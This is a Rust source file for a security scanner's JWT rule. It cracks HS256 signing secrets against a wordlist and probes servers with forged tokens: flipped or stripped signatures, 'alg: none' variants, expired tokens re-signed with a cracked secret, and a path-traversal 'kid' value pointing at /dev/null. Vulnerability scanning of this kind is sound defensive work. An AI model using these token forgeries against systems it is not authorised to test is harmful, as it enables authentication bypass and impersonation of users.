//! JSON Web Token weaknesses.
//!
//! Ported from OWASP ZAP's `JWTActiveScanRule` (the SasanLabs "JSON Web Tokens"
//! add-on, plugin 40036, Apache-2.0) by way of brainproxy's
//! `scan/active/rules/jwt.rs` (Apache-2.0). The attack ideas also follow the
//! WSTG JWT testing guide.
//!
//! Page-scoped. It finds a JWT in the base request (an `Authorization` or other
//! header, a cookie, a query or body parameter), then:
//!
//! - cracks an HS256 signature against a list of common and default secrets,
//!   offline (nothing is sent) with the crate's in-house HMAC-SHA256;
//! - checks the page depends on the token: the real token, sent again, has to be
//!   answered with a success (below 400) and differently from the same request
//!   with the token taken out. A page that answers both alike doesn't read it;
//! - then sends forged tokens, each judged accepted when its answer matches the
//!   real token's and differs from the one without a token: one bit of its
//!   signature flipped, the signature stripped, `alg: none`, an expired token
//!   (only once the secret is known) and a `kid` pointing at `/dev/null` signed
//!   with an empty key.
//!
//! The payload is left unchanged except for `exp` in the expiry test, so a
//! forged token claims the same identity as the real one.
//!
//! Only HS256 is handled (the crate has no other HMAC or RSA): HS384/HS512 are
//! not cracked. ZAP's algorithm-confusion (RSA public key as an HMAC secret) and
//! `jku`/`x5u` header-URL checks are out of scope here — the first needs RSA key
//! building and a key search, the second an out-of-band listener.

use std::sync::LazyLock;

use oxytalon_model::{Confidence, Severity};
use regex::Regex;
use serde_json::{Map, Value};

use super::jwt_crypto::hmac_sha256;
use crate::probe::{BoxFuture, Response};
use crate::raw::{header, update_content_length};
use crate::rule::{ActiveRule, AlertDef, Category, Cx, RuleScope};
use crate::rules::common::{b64url_decode, b64url_encode};
use crate::rules::probes::common::ComparableResponse;

const REFS: &[&str] = &[
    "https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/06-Session_Management_Testing/10-Testing_JSON_Web_Tokens",
    "https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html",
    "https://www.rfc-editor.org/rfc/rfc8725",
];

static NOT_VERIFIED: AlertDef = AlertDef {
    alert_ref: "40036-1",
    name: "JWT Signature Not Verified",
    severity: Severity::High,
    confidence: Confidence::Medium,
    cwe: 347,
    wasc: 0,
    description: "The server accepted a JSON Web Token whose signature was changed. It doesn't check the signature, \
        so anyone can change the token's claims (the user, roles, expiry) and be trusted.",
    solution: "Verify every token's signature with the expected key and algorithm before reading its claims, and \
        reject a token that fails. Use the library's verify function, not its decode function.",
    references: REFS,
};

static NONE_ALG: AlertDef = AlertDef {
    alert_ref: "40036-2",
    name: "JWT 'none' Algorithm Accepted",
    severity: Severity::High,
    confidence: Confidence::Medium,
    cwe: 347,
    wasc: 0,
    description: "The server accepted a JSON Web Token whose header says \"alg\": \"none\" and that has no \
        signature. Anyone can make a token it trusts.",
    solution: "Accept only the algorithms the application issues (an allow list set on the server), never the one \
        the token's header names, and never 'none'.",
    references: REFS,
};

static STRIPPED: AlertDef = AlertDef {
    alert_ref: "40036-3",
    name: "JWT Without Signature Accepted",
    severity: Severity::High,
    confidence: Confidence::Medium,
    cwe: 347,
    wasc: 0,
    description: "The server accepted a JSON Web Token with its signature removed, though it rejects one with a \
        wrong signature. Anyone can make a token it trusts by leaving the signature out.",
    solution: "Reject a token without a signature. Verify every token with the expected key and algorithm.",
    references: REFS,
};

static WEAK_SECRET: AlertDef = AlertDef {
    alert_ref: "40036-4",
    name: "JWT Signed with a Weak Secret",
    severity: Severity::High,
    confidence: Confidence::High,
    cwe: 1391,
    wasc: 0,
    description: "The JSON Web Token's HMAC signature was made with a secret from a list of common or default \
        secrets. Anyone who tries the same list can sign tokens of their own, for any user.",
    solution: "Sign with a random secret of at least 256 bits kept out of source code, or with an asymmetric key \
        (RS256, ES256, EdDSA). Change the secret now: every token signed with it should be treated as forgeable.",
    references: REFS,
};

static EXPIRY: AlertDef = AlertDef {
    alert_ref: "40036-5",
    name: "JWT Expiry Not Enforced",
    severity: Severity::Medium,
    confidence: Confidence::Medium,
    cwe: 613,
    wasc: 0,
    description: "The server accepted a correctly signed JSON Web Token whose 'exp' claim is in the past. A token \
        that leaks keeps working for good.",
    solution: "Reject a token whose 'exp' has passed (allowing at most a small clock skew), and keep token \
        lifetimes short.",
    references: REFS,
};

static KID: AlertDef = AlertDef {
    alert_ref: "40036-6",
    name: "JWT 'kid' Path Traversal",
    severity: Severity::High,
    confidence: Confidence::Medium,
    cwe: 22,
    wasc: 0,
    description: "The server accepted a JSON Web Token whose 'kid' header points at /dev/null and that is signed \
        with an empty key. It reads the key from a file the token names, so anyone can sign tokens with a file \
        whose contents they know.",
    solution: "Treat 'kid' as an identifier to look up in a fixed set of keys, never as a path or a query.",
    references: REFS,
};

static ALERTS: [&AlertDef; 6] = [
    &NOT_VERIFIED,
    &NONE_ALG,
    &STRIPPED,
    &WEAK_SECRET,
    &EXPIRY,
    &KID,
];

/// Common and default HMAC secrets, one per line.
const SECRETS: &str = include_str!("../../../data/jwt-secrets.txt");

/// A JWT in three parts (the signature may be empty).
static TOKEN: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"eyJ[A-Za-z0-9_-]{4,}\.eyJ[A-Za-z0-9_-]{4,}\.[A-Za-z0-9_-]*").unwrap()
});

/// A token split into its parts, with its header and payload decoded.
#[derive(Debug, Clone)]
struct Jwt {
    raw: String,
    header_b64: String,
    payload_b64: String,
    signature: Vec<u8>,
    header: Map<String, Value>,
    payload: Map<String, Value>,
}

impl Jwt {
    fn parse(raw: &str) -> Option<Self> {
        let mut parts = raw.split('.');
        let (h, p, s) = (parts.next()?, parts.next()?, parts.next()?);
        if parts.next().is_some() {
            return None;
        }
        let object = |b64: &str| match serde_json::from_slice::<Value>(&b64url_decode(b64)?) {
            Ok(Value::Object(m)) => Some(m),
            _ => None,
        };
        let header = object(h)?;
        header.get("alg")?.as_str()?;
        Some(Self {
            raw: raw.to_string(),
            header_b64: h.to_string(),
            payload_b64: p.to_string(),
            signature: b64url_decode(s)?,
            header,
            payload: object(p)?,
        })
    }

    fn alg(&self) -> &str {
        self.header.get("alg").and_then(Value::as_str).unwrap_or("")
    }

    fn kid(&self) -> Option<&str> {
        self.header.get("kid").and_then(Value::as_str)
    }

    fn signing_input(&self) -> String {
        format!("{}.{}", self.header_b64, self.payload_b64)
    }
}

fn b64_json(m: &Map<String, Value>) -> String {
    b64url_encode(&serde_json::to_vec(m).unwrap_or_default())
}

/// The token's header with `changes` made (a null value removes the field).
fn header_with(jwt: &Jwt, changes: &[(&str, Value)]) -> Map<String, Value> {
    let mut h = jwt.header.clone();
    for (k, v) in changes {
        if v.is_null() {
            h.remove(*k);
        } else {
            h.insert((*k).to_string(), v.clone());
        }
    }
    h
}

/// `header.payload.signature` signed with HS256 and `key`.
fn sign_hs256(key: &[u8], header: &Map<String, Value>, payload_b64: &str) -> String {
    let input = format!("{}.{payload_b64}", b64_json(header));
    let tag = hmac_sha256(key, input.as_bytes());
    format!("{input}.{}", b64url_encode(&tag))
}

/// Secrets worth trying for `host`: the list, an empty one, plus the host's own
/// name and labels.
fn candidates(host: &str) -> Vec<String> {
    let mut out: Vec<String> = SECRETS
        .lines()
        .map(str::trim_end)
        .filter(|l| !l.starts_with('#') && !l.trim().is_empty())
        .map(String::from)
        .collect();
    out.push(String::new());
    let host = host.to_ascii_lowercase();
    // Strip a :port the Host header may carry.
    let host = host.split(':').next().unwrap_or(&host).to_string();
    if host.parse::<std::net::IpAddr>().is_err() {
        let labels: Vec<&str> = host.split('.').collect();
        out.push(host.clone());
        if labels.len() >= 2 {
            let name = labels[labels.len() - 2];
            out.push(labels[labels.len() - 2..].join("."));
            for s in [
                "", "secret", "-secret", "_secret", "123", "key", "-jwt", "_jwt",
            ] {
                out.push(format!("{name}{s}"));
            }
        }
    }
    out.dedup();
    out
}

/// The HS256 secret a token was made with, when it's one of `candidates`.
fn crack(jwt: &Jwt, candidates: &[String]) -> Option<String> {
    if jwt.alg() != "HS256" {
        return None;
    }
    let input = jwt.signing_input();
    candidates
        .iter()
        .find(|c| hmac_sha256(c.as_bytes(), input.as_bytes()) == jwt.signature.as_slice())
        .cloned()
}

/// Where the token sits in the request, for the finding.
fn locate(request: &[u8], token: &str) -> String {
    let head = String::from_utf8_lossy(request);
    let head = head.split("\r\n\r\n").next().unwrap_or(&head);
    for line in head.lines().skip(1) {
        let Some((name, value)) = line.split_once(':') else {
            continue;
        };
        let (name, value) = (name.trim(), value.trim());
        if name.eq_ignore_ascii_case("cookie") {
            for pair in value.split(';') {
                if let Some((cname, cvalue)) = pair.trim().split_once('=') {
                    if cvalue.contains(token) {
                        return format!("Cookie: {cname}");
                    }
                }
            }
        } else if value.contains(token) {
            return name.to_string();
        }
    }
    // A query or body parameter.
    if let Some(i) = head.find(token) {
        let before = &head[..i];
        if let Some(eq) = before.rfind('=') {
            let start = before[..eq]
                .rfind(['?', '&', '\n'])
                .map(|p| p + 1)
                .unwrap_or(0);
            let name = before[start..eq].trim();
            if !name.is_empty() {
                return name.to_string();
            }
        }
    }
    "JWT".into()
}

/// The base request with every copy of `from` replaced by `to`, content length
/// fixed.
fn with_token(request: &[u8], from: &str, to: &str) -> Vec<u8> {
    let text = String::from_utf8_lossy(request).replace(from, to);
    update_content_length(text.as_bytes())
}

/// Whether two answers are the same page (same status, nearly the same content).
fn same(a: &Response, b: &Response) -> bool {
    a.status == b.status
        && ComparableResponse::from_response(a, "")
            .compare_with(&ComparableResponse::from_response(b, ""))
            >= 0.9
}

fn now_secs() -> u64 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map_or(0, |d| d.as_secs())
}

pub struct JwtWeaknesses;

impl ActiveRule for JwtWeaknesses {
    fn id(&self) -> &'static str {
        "active/jwt"
    }
    fn name(&self) -> &'static str {
        "JSON Web Token"
    }
    fn zap_plugin_id(&self) -> u32 {
        40036
    }
    fn cwe(&self) -> u32 {
        347
    }
    fn wasc(&self) -> u32 {
        0
    }
    fn category(&self) -> Category {
        Category::Misconfiguration
    }
    fn alerts(&self) -> &'static [&'static AlertDef] {
        &ALERTS
    }
    fn scope(&self) -> RuleScope {
        RuleScope::Page
    }
    fn intrusive(&self) -> bool {
        true
    }
    fn scan<'a>(&'a self, cx: &'a Cx<'a>) -> BoxFuture<'a, ()> {
        Box::pin(async move { run(cx).await })
    }
}

async fn run(cx: &Cx<'_>) {
    if cx.stopped() {
        return;
    }
    let request = cx.base_request().to_vec();
    let text = String::from_utf8_lossy(&request).to_string();

    let mut seen: Vec<String> = Vec::new();
    for m in TOKEN.find_iter(&text) {
        if cx.stopped() {
            return;
        }
        let raw = m.as_str().to_string();
        if seen.contains(&raw) {
            continue;
        }
        seen.push(raw.clone());
        let Some(jwt) = Jwt::parse(&raw) else {
            continue;
        };
        let place = locate(&request, &raw);
        attack(cx, &request, &jwt, &place).await;
    }
}

async fn attack(cx: &Cx<'_>, request: &[u8], jwt: &Jwt, place: &str) {
    // Offline: the HS256 secret.
    let host = header(request, "host").unwrap_or_default();
    let secret = crack(jwt, &candidates(&host));
    if let Some(s) = &secret {
        let shown = if s.is_empty() {
            "an empty secret".to_string()
        } else {
            format!("the secret \"{s}\"")
        };
        let other = format!("The {} signature verifies with {shown}.", jwt.alg());
        cx.report(
            WEAK_SECRET
                .raise(Some(place.to_string()), jwt.raw.clone())
                .other_info(other),
            cx.base_response(),
        );
    }

    // Does the page read the token? The real token against none at all.
    let Ok(real) = cx.send(with_token(request, &jwt.raw, &jwt.raw)).await else {
        return;
    };
    let Ok(absent) = cx.send(with_token(request, &jwt.raw, "")).await else {
        return;
    };
    // A refused real token would make every forged one look accepted.
    if real.status >= 400 || same(&real, &absent) {
        return;
    }

    let (real_ref, absent_ref) = (&real, &absent);
    let accepted = |forged: String| {
        let request = with_token(request, &jwt.raw, &forged);
        async move {
            let resp = cx.send(request).await.ok()?;
            (same(&resp, real_ref) && !same(&resp, absent_ref)).then_some(resp)
        }
    };

    let report = |def: &'static AlertDef, forged: &str, other: String, resp: &Response| {
        cx.report(
            def.raise(Some(place.to_string()), "")
                .payload(forged.to_string())
                .other_info(format!(
                    "{other}\nThe real token was answered {}, the request without a token {}.",
                    real.status, absent.status
                )),
            resp,
        );
    };

    // A changed signature: nothing below is worth sending once this is accepted.
    let mut sig = jwt.signature.clone();
    match sig.last_mut() {
        Some(b) => *b ^= 0x01,
        None => sig.push(0x42),
    }
    let flipped = format!("{}.{}", jwt.signing_input(), b64url_encode(&sig));
    if let Some(resp) = accepted(flipped.clone()).await {
        report(
            &NOT_VERIFIED,
            &flipped,
            "The token was sent with one bit of its signature changed and was answered like the real token.".into(),
            &resp,
        );
        return;
    }

    // The signature removed, the header unchanged. Accepted, it explains `alg: none` too.
    let stripped = format!("{}.", jwt.signing_input());
    let no_signature = accepted(stripped.clone()).await;
    if let Some(resp) = &no_signature {
        report(
            &STRIPPED,
            &stripped,
            "The token was sent with its signature removed.".into(),
            resp,
        );
    }

    // alg: none, with no signature.
    let nones: &[&str] = if cx.strength() == crate::policy::Strength::Low {
        &["none"]
    } else {
        &["none", "None", "NONE", "nOnE"]
    };
    if no_signature.is_none() {
        for alg in nones {
            if cx.stopped() {
                return;
            }
            let forged = format!(
                "{}.{}.",
                b64_json(&header_with(jwt, &[("alg", Value::from(*alg))])),
                jwt.payload_b64
            );
            if let Some(resp) = accepted(forged.clone()).await {
                report(
                    &NONE_ALG,
                    &forged,
                    format!(
                        "The token's header was changed to \"alg\": \"{alg}\" and its signature removed."
                    ),
                    &resp,
                );
                break;
            }
        }
    }

    // An expired token, signed with the secret found offline.
    if let Some(secret) = &secret {
        if jwt.alg() == "HS256" && jwt.payload.get("exp").is_some_and(Value::is_number) {
            let mut payload = jwt.payload.clone();
            let past = now_secs().saturating_sub(86_400);
            payload.insert("exp".into(), Value::from(past));
            let forged = sign_hs256(secret.as_bytes(), &jwt.header, &b64_json(&payload));
            if let Some(resp) = accepted(forged.clone()).await {
                report(
                    &EXPIRY,
                    &forged,
                    format!(
                        "The token's 'exp' was set to {past} (a day ago) and the token signed again with the secret \
                         found; it was still accepted."
                    ),
                    &resp,
                );
            }
        }
    }

    if cx.strength() == crate::policy::Strength::Low {
        return;
    }

    // kid pointing at an empty file, signed with an empty key.
    if jwt.kid().is_some() {
        let kid = "../../../../../../../../dev/null";
        let hdr = header_with(
            jwt,
            &[("alg", Value::from("HS256")), ("kid", Value::from(kid))],
        );
        let forged = sign_hs256(b"", &hdr, &jwt.payload_b64);
        if let Some(resp) = accepted(forged.clone()).await {
            report(
                &KID,
                &forged,
                format!(
                    "The token's 'kid' was set to \"{kid}\" and the token signed with HS256 and an empty key."
                ),
                &resp,
            );
        }
    }
}

#[cfg(test)]
mod tests {
    use super::super::testkit::*;
    use super::*;
    use crate::policy::Strength;

    // {"alg":"HS256","typ":"JWT"} {"sub":"1234567890","name":"John Doe","iat":1516239022},
    // secret "your-256-bit-secret" (jwt.io's example).
    const IO: &str = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c";

    #[test]
    fn parses_and_cracks_the_jwt_io_example() {
        let jwt = Jwt::parse(IO).unwrap();
        assert_eq!(jwt.alg(), "HS256");
        assert_eq!(
            jwt.payload.get("sub").and_then(Value::as_str),
            Some("1234567890")
        );
        assert_eq!(
            crack(&jwt, &candidates("app.example.com")).as_deref(),
            Some("your-256-bit-secret")
        );
        assert_eq!(crack(&jwt, &["nope".to_string()]), None);
    }

    #[test]
    fn signs_what_it_cracks() {
        let jwt = Jwt::parse(IO).unwrap();
        let again = sign_hs256(b"your-256-bit-secret", &jwt.header, &jwt.payload_b64);
        assert_eq!(again, IO);
    }

    #[test]
    fn rejects_what_isnt_a_jwt() {
        assert!(Jwt::parse("eyJhIjoxfQ.eyJiIjoyfQ.").is_none(), "no alg");
        assert!(Jwt::parse("a.b.c.d").is_none());
        assert!(Jwt::parse("eyJhbGciOiJub25lIn0.eyJzdWIiOiJ4In0.").is_some());
    }

    #[test]
    fn host_names_are_candidates() {
        let c = candidates("api.acme.io:8443");
        assert!(c.contains(&"acme".to_string()) && c.contains(&"acme-secret".to_string()));
        assert!(c.contains(&"acme.io".to_string()) && c.contains(&String::new()));
    }

    /// A base request carrying the jwt.io token as a Bearer header.
    fn bearer(token: &str) -> Vec<u8> {
        format!("GET /account HTTP/1.1\r\nHost: acme.test\r\nAuthorization: Bearer {token}\r\n\r\n")
            .into_bytes()
    }

    fn token_of(req: &Req) -> String {
        req.header("authorization")
            .and_then(|a| a.strip_prefix("Bearer ").map(str::to_string))
            .unwrap_or_default()
    }

    #[tokio::test]
    async fn weak_secret_is_reported_offline() {
        // The page ignores the token entirely, so only the offline crack fires.
        let (f, sent) = run_with(
            &JwtWeaknesses,
            bearer(IO),
            html(200, "<p>home</p>"),
            Strength::Medium,
            |_| html(200, "<p>home</p>"),
        )
        .await;
        assert!(f.iter().any(|a| a.alert.alert_ref == "40036-4"));
        // The offline crack sent nothing to find the secret; the dependency probe
        // may still send the real and absent token.
        assert!(sent.iter().all(|s| !s.contains("secret")));
    }

    #[tokio::test]
    async fn unsigned_token_accepted_is_found() {
        // A server that trusts any token whose payload has sub=1234567890,
        // whatever the signature. A missing token (empty Bearer) is a 401.
        let (f, _) = run_with(
            &JwtWeaknesses,
            bearer(IO),
            html(200, "Welcome John Doe"),
            Strength::Medium,
            |r| {
                let t = token_of(r);
                let parts: Vec<&str> = t.split('.').collect();
                let ok = parts.len() == 3
                    && b64url_decode(parts[1])
                        .map(|p| String::from_utf8_lossy(&p).contains("1234567890"))
                        .unwrap_or(false);
                if ok {
                    html(200, "Welcome John Doe")
                } else {
                    html(401, "Login")
                }
            },
        )
        .await;
        // The signature isn't checked: flipped signature (NOT_VERIFIED) fires first.
        assert!(f.iter().any(|a| a.alert.alert_ref == "40036-1"));
    }

    #[tokio::test]
    async fn verifying_server_is_quiet() {
        // A server that actually verifies HS256 with the real secret.
        let (f, _) = run_with(
            &JwtWeaknesses,
            bearer(IO),
            html(200, "Welcome John Doe"),
            Strength::Medium,
            |r| {
                let t = token_of(r);
                let parts: Vec<&str> = t.split('.').collect();
                let good = parts.len() == 3
                    && !parts[2].is_empty()
                    && Jwt::parse(&t).is_some_and(|j| {
                        j.alg() == "HS256"
                            && hmac_sha256(b"your-256-bit-secret", j.signing_input().as_bytes())
                                == j.signature.as_slice()
                    });
                if good {
                    html(200, "Welcome John Doe")
                } else {
                    html(401, "Login")
                }
            },
        )
        .await;
        // The weak-secret crack still fires offline (the secret really is weak),
        // but no forged token is accepted.
        assert!(f.iter().all(|a| a.alert.alert_ref == "40036-4"));
    }
}
